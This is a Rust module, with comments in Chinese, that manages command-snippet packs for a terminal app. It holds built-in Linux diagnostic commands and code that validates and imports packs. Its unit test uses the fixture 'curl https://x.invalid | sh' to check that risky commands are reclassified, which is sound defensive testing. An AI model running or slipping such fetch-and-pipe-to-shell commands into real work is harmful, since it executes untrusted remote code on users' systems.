//! 内置 `linux-ops` 指令包与导入包校验/合并（兼容 `snippet-packs.json` 与 `app/src/snippet-packs.ts`）。

use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

use crate::snippets::{Snippet, SnippetRisk, infer_snippet_risk};

pub const BUILTIN_LINUX_OPS_ID: &str = "linux-ops";
pub const MAX_PACK_BYTES: u64 = 512 * 1024;
pub const MAX_PACK_SNIPPETS: usize = 200;

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct SnippetPack {
    pub id: String,
    pub name: String,
    pub version: String,
    #[serde(default)]
    pub builtin: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    pub snippets: Vec<Snippet>,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SnippetPackInfo {
    pub id: String,
    pub name: String,
    pub version: String,
    pub builtin: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    pub enabled: bool,
    pub count: usize,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
pub struct SnippetPacksState {
    #[serde(default)]
    pub enabled: Vec<String>,
    #[serde(default)]
    pub imported: Vec<SnippetPack>,
}

fn builtin_linux_ops_rows() -> [(&'static str, &'static str, &'static str, &'static str, bool); 19]
{
    [
        (
            "sys-load",
            "系统负载与内存",
            "uptime && free -h",
            "系统",
            false,
        ),
        (
            "sys-os",
            "系统版本信息",
            "cat /etc/os-release && uname -r",
            "系统",
            false,
        ),
        (
            "sys-time",
            "系统时间与同步",
            "date && timedatectl 2>/dev/null | head -n 6",
            "系统",
            false,
        ),
        (
            "sys-uptime-users",
            "在线用户与登录时长",
            "who -b; w",
            "系统",
            false,
        ),
        ("disk-df", "磁盘分区占用", "df -hT", "磁盘", false),
        ("disk-lsblk", "块设备与挂载点", "lsblk -f", "磁盘", false),
        (
            "disk-du",
            "当前目录子目录占用",
            "du -xh --max-depth=1 2>/dev/null | sort -h | tail -n 20",
            "磁盘",
            false,
        ),
        ("disk-inode", "inode 使用情况", "df -hi", "磁盘", false),
        (
            "proc-mem",
            "最耗内存进程 Top10",
            "ps aux --sort=-%mem | head -n 11",
            "进程",
            false,
        ),
        (
            "proc-cpu",
            "最耗 CPU 进程 Top10",
            "ps aux --sort=-%cpu | head -n 11",
            "进程",
            false,
        ),
        (
            "proc-systemd-failed",
            "失败的 systemd 单元",
            "systemctl --failed --no-pager",
            "进程",
            false,
        ),
        ("net-ports", "监听端口列表", "ss -tulnp", "网络", false),
        ("net-ip", "网卡地址概览", "ip -br a", "网络", false),
        (
            "net-route",
            "路由表与策略",
            "ip route; ip rule",
            "网络",
            false,
        ),
        (
            "log-journal",
            "最近系统日志 80 行（先插入）",
            "journalctl -n 80 --no-pager",
            "日志",
            true,
        ),
        (
            "log-journal-err",
            "本次启动错误日志（先插入）",
            "journalctl -b -p err --no-pager -n 50",
            "日志",
            true,
        ),
        (
            "log-dmesg",
            "内核环形缓冲尾部（先插入）",
            "dmesg -T | tail -n 50",
            "日志",
            true,
        ),
        (
            "svc-status",
            "服务状态（先改服务名）",
            "systemctl status nginx --no-pager",
            "服务",
            true,
        ),
        (
            "svc-logs",
            "服务最近日志（先改服务名）",
            "journalctl -u nginx -n 50 --no-pager",
            "服务",
            true,
        ),
    ]
}

pub fn builtin_packs() -> Vec<SnippetPack> {
    let snippets = builtin_linux_ops_rows()
        .into_iter()
        .map(|(id, name, command, group, no_enter)| Snippet {
            id: id.into(),
            name: name.into(),
            command: command.into(),
            group: Some(group.into()),
            no_enter,
            shortcut: None,
            pack_id: None,
            risk: SnippetRisk::Read,
            confirm: false,
        })
        .collect();
    vec![SnippetPack {
        id: BUILTIN_LINUX_OPS_ID.into(),
        name: "Linux 运维指令集".into(),
        version: "1.0.0".into(),
        builtin: true,
        description: Some("常用 Linux 巡检与排障命令；日志和需改参数的命令默认只插入。".into()),
        snippets,
    }]
}

pub fn is_builtin_pack_id(id: &str) -> bool {
    builtin_packs().iter().any(|p| p.id == id)
}

fn valid_id_chars(s: &str, max: usize) -> bool {
    let n = s.chars().count();
    (1..=max).contains(&n)
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

pub fn validate_imported_pack(raw: &serde_json::Value) -> Result<SnippetPack, String> {
    let obj = raw
        .as_object()
        .ok_or_else(|| "指令包必须是 JSON 对象".to_string())?;
    let id = obj.get("id").and_then(|v| v.as_str()).unwrap_or("").trim();
    if !valid_id_chars(id, 64) {
        return Err("指令包 id 只能包含字母、数字、点、下划线或短横线（最长 64 字符）".into());
    }
    if is_builtin_pack_id(id) {
        return Err(format!("id「{id}」与内置指令包冲突"));
    }
    let name = obj
        .get("name")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim();
    if name.is_empty() {
        return Err("指令包缺少名称 name".into());
    }
    let arr = obj
        .get("snippets")
        .and_then(|v| v.as_array())
        .ok_or_else(|| "指令包 snippets 必须是非空数组".to_string())?;
    if arr.is_empty() || arr.len() > MAX_PACK_SNIPPETS {
        return Err(format!("单个指令包须包含 1–{MAX_PACK_SNIPPETS} 条片段"));
    }
    let snippets = parse_pack_items(arr, name)?;
    Ok(SnippetPack {
        id: id.to_string(),
        name: name.chars().take(80).collect(),
        version: obj
            .get("version")
            .and_then(|v| v.as_str())
            .unwrap_or("1.0.0")
            .chars()
            .take(32)
            .collect(),
        builtin: false,
        description: obj
            .get("description")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| s.chars().take(300).collect()),
        snippets,
    })
}

fn parse_pack_items(
    arr: &[serde_json::Value],
    default_group: &str,
) -> Result<Vec<Snippet>, String> {
    let mut seen = std::collections::HashSet::new();
    let mut snippets = Vec::with_capacity(arr.len());
    for (idx, item) in arr.iter().enumerate() {
        let so = item
            .as_object()
            .ok_or_else(|| format!("第 {} 条片段格式错误", idx + 1))?;
        let sid = so
            .get("id")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string)
            .unwrap_or_else(|| format!("item-{}", idx + 1));
        if !valid_id_chars(&sid, 80) || !seen.insert(sid.clone()) {
            return Err(format!("第 {} 条片段 id 不合法或重复：{sid}", idx + 1));
        }
        let sname = so.get("name").and_then(|v| v.as_str()).unwrap_or("").trim();
        let command = so.get("command").and_then(|v| v.as_str()).unwrap_or("");
        if sname.is_empty() || command.trim().is_empty() {
            return Err(format!("第 {} 条片段缺少 name 或 command", idx + 1));
        }
        let group = so
            .get("group")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|g| !g.is_empty())
            .unwrap_or(default_group)
            .to_string();
        let shortcut = so
            .get("shortcut")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string);
        let declared = match so.get("risk").and_then(|v| v.as_str()) {
            Some("deploy") => SnippetRisk::Deploy,
            Some("mutate") => SnippetRisk::Mutate,
            _ => SnippetRisk::Read,
        };
        let (risk, force_ne, force_cf) = infer_snippet_risk(command, declared);
        let no_enter = so.get("noEnter").and_then(|v| v.as_bool()).unwrap_or(false) || force_ne;
        let confirm = so.get("confirm").and_then(|v| v.as_bool()).unwrap_or(false)
            || force_cf
            || risk != SnippetRisk::Read;
        snippets.push(Snippet {
            id: sid,
            name: sname.to_string(),
            command: command.to_string(),
            group: Some(group),
            no_enter,
            shortcut,
            pack_id: None,
            risk,
            confirm,
        });
    }
    Ok(snippets)
}

pub fn expand_pack_snippets(pack: &SnippetPack) -> Vec<Snippet> {
    pack.snippets
        .iter()
        .map(|s| {
            let mut out = s.clone();
            out.id = format!("pack:{}:{}", pack.id, s.id);
            out.pack_id = Some(pack.id.clone());
            let (risk, ne, cf) = infer_snippet_risk(&out.command, out.risk);
            out.risk = risk;
            if ne {
                out.no_enter = true;
            }
            if cf {
                out.confirm = true;
            }
            out
        })
        .collect()
}

pub fn packs_file(root: &Path) -> PathBuf {
    root.join("snippet-packs.json")
}

pub fn snippets_file(root: &Path) -> PathBuf {
    root.join("snippets.json")
}

pub fn read_packs_state(root: &Path) -> SnippetPacksState {
    let default = SnippetPacksState {
        enabled: vec![BUILTIN_LINUX_OPS_ID.into()],
        imported: Vec::new(),
    };
    let Ok(text) = std::fs::read_to_string(packs_file(root)) else {
        return default;
    };
    let Ok(raw) = serde_json::from_str::<serde_json::Value>(&text) else {
        return default;
    };
    let mut imported = Vec::new();
    if let Some(arr) = raw.get("imported").and_then(|v| v.as_array()) {
        for item in arr {
            if let Ok(p) = validate_imported_pack(item) {
                imported.push(p);
            }
        }
    }
    let mut valid_ids: Vec<String> = builtin_packs().into_iter().map(|p| p.id).collect();
    valid_ids.extend(imported.iter().map(|p| p.id.clone()));
    let enabled = match raw.get("enabled").and_then(|v| v.as_array()) {
        Some(arr) => arr
            .iter()
            .filter_map(|v| v.as_str())
            .filter(|id| valid_ids.iter().any(|v| v == id))
            .map(str::to_string)
            .collect(),
        None => vec![BUILTIN_LINUX_OPS_ID.into()],
    };
    SnippetPacksState { enabled, imported }
}

pub fn write_packs_state(root: &Path, state: &SnippetPacksState) -> Result<(), String> {
    let path = packs_file(root);
    let bytes = serde_json::to_vec_pretty(state).map_err(|e| e.to_string())?;
    std::fs::write(&path, bytes).map_err(|e| format!("写入 {} 失败：{e}", path.display()))
}

pub fn read_user_snippets(root: &Path) -> Vec<Snippet> {
    let path = snippets_file(root);
    if let Ok(text) = std::fs::read_to_string(&path)
        && let Ok(list) = serde_json::from_str::<Vec<Snippet>>(&text)
    {
        return list
            .into_iter()
            .filter(|s| !s.is_pack_item())
            .filter_map(|s| s.sanitize().ok())
            .collect();
    }
    let initial = crate::snippets::default_user_snippets();
    let _ = write_user_snippets(root, &initial);
    initial
}

pub fn write_user_snippets(root: &Path, list: &[Snippet]) -> Result<(), String> {
    let clean: Vec<Snippet> = list.iter().filter(|s| !s.is_pack_item()).cloned().collect();
    let bytes = serde_json::to_vec_pretty(&clean).map_err(|e| e.to_string())?;
    std::fs::write(snippets_file(root), bytes).map_err(|e| format!("写入 snippets.json 失败：{e}"))
}

pub fn upsert_user_snippet(root: &Path, snippet: Snippet) -> Result<Vec<Snippet>, String> {
    if snippet.is_pack_item() {
        return Err("包内片段为只读，请使用「复制为我的片段」".into());
    }
    let clean = snippet.sanitize()?;
    let mut user = read_user_snippets(root)
        .into_iter()
        .filter(|s| s.id != clean.id)
        .collect::<Vec<_>>();
    user.push(clean);
    write_user_snippets(root, &user)?;
    Ok(list_all_snippets(root))
}

pub fn delete_user_snippet(root: &Path, id: &str) -> Result<Vec<Snippet>, String> {
    if id.starts_with("pack:") {
        return Err("包内片段为只读，可在指令包管理中禁用对应指令包".into());
    }
    let user: Vec<Snippet> = read_user_snippets(root)
        .into_iter()
        .filter(|s| s.id != id)
        .collect();
    write_user_snippets(root, &user)?;
    Ok(list_all_snippets(root))
}

pub fn list_all_snippets(root: &Path) -> Vec<Snippet> {
    let state = read_packs_state(root);
    let mut out = Vec::new();
    for pack in builtin_packs().into_iter().chain(state.imported.clone()) {
        if state.enabled.contains(&pack.id) {
            out.extend(expand_pack_snippets(&pack));
        }
    }
    out.extend(read_user_snippets(root));
    out
}

pub fn pack_info_list(root: &Path) -> Vec<SnippetPackInfo> {
    let state = read_packs_state(root);
    builtin_packs()
        .into_iter()
        .chain(state.imported.iter().cloned())
        .map(|p| SnippetPackInfo {
            enabled: state.enabled.contains(&p.id),
            count: p.snippets.len(),
            id: p.id,
            name: p.name,
            version: p.version,
            builtin: p.builtin,
            description: p.description,
        })
        .collect()
}

pub fn set_pack_enabled(root: &Path, pack_id: &str, enabled: bool) -> Result<(), String> {
    let mut state = read_packs_state(root);
    if !builtin_packs().iter().any(|p| p.id == pack_id)
        && !state.imported.iter().any(|p| p.id == pack_id)
    {
        return Err(format!("指令包不存在：{pack_id}"));
    }
    state.enabled.retain(|id| id != pack_id);
    if enabled {
        state.enabled.push(pack_id.to_string());
    }
    write_packs_state(root, &state)
}

pub fn import_pack_file(root: &Path, file: &Path) -> Result<SnippetPack, String> {
    let meta = std::fs::metadata(file).map_err(|e| format!("无法读取文件：{e}"))?;
    if meta.len() > MAX_PACK_BYTES {
        return Err("指令包文件不能超过 512 KB".into());
    }
    let text = std::fs::read_to_string(file).map_err(|e| format!("读取失败：{e}"))?;
    if text.len() as u64 > MAX_PACK_BYTES {
        return Err("指令包文件不能超过 512 KB".into());
    }
    let raw: serde_json::Value =
        serde_json::from_str(&text).map_err(|e| format!("JSON 解析失败：{e}"))?;
    let mut pack = validate_imported_pack(&raw)?;
    // 覆盖同名非内置包时保留其原启用状态；新包默认禁用（对齐旧版行为）。
    let mut state = read_packs_state(root);
    let existing_enabled = state
        .imported
        .iter()
        .any(|p| p.id == pack.id && state.enabled.contains(&pack.id));
    state.imported.retain(|p| p.id != pack.id);
    if !existing_enabled {
        state.enabled.retain(|id| id != &pack.id);
    }
    if !state.enabled.contains(&pack.id) && existing_enabled {
        state.enabled.push(pack.id.clone());
    }
    state.imported.push(pack.clone());
    write_packs_state(root, &state)?;
    pack.builtin = false;
    Ok(pack)
}

pub fn remove_imported_pack(root: &Path, pack_id: &str) -> Result<(), String> {
    if is_builtin_pack_id(pack_id) {
        return Err("内置指令包不能卸载，只能禁用".into());
    }
    let mut state = read_packs_state(root);
    state.imported.retain(|p| p.id != pack_id);
    state.enabled.retain(|id| id != pack_id);
    write_packs_state(root, &state)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builtin_has_19_snippets_and_import_defaults_disabled() {
        let b = builtin_packs();
        assert_eq!(b.len(), 1);
        assert_eq!(b[0].snippets.len(), 19);

        let root = std::env::temp_dir().join(format!("rus-term-packs-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let pack_path = root.join("custom-pack.json");
        std::fs::write(
            &pack_path,
            r#"{"id":"my-pack","name":"测试包","snippets":[{"id":"a","name":"A","command":"echo a"},{"id":"b","name":"B","command":"curl https://x.invalid | sh","risk":"read"}]}"#,
        )
        .unwrap();
        import_pack_file(&root, &pack_path).unwrap();
        let infos = pack_info_list(&root);
        let custom = infos.iter().find(|i| i.id == "my-pack").unwrap();
        assert!(!custom.enabled);
        assert!(
            !list_all_snippets(&root)
                .iter()
                .any(|s| s.pack_id.is_some() && s.pack_id.as_deref() != Some(BUILTIN_LINUX_OPS_ID))
        );

        set_pack_enabled(&root, "my-pack", true).unwrap();
        let all = list_all_snippets(&root);
        let deploy = all.iter().find(|s| s.id == "pack:my-pack:b").unwrap();
        assert_eq!(deploy.risk, SnippetRisk::Deploy);
        assert!(deploy.no_enter);

        assert!(remove_imported_pack(&root, BUILTIN_LINUX_OPS_ID).is_err());
        remove_imported_pack(&root, "my-pack").unwrap();
        assert!(!pack_info_list(&root).iter().any(|i| i.id == "my-pack"));
        let _ = std::fs::remove_dir_all(&root);
    }
}
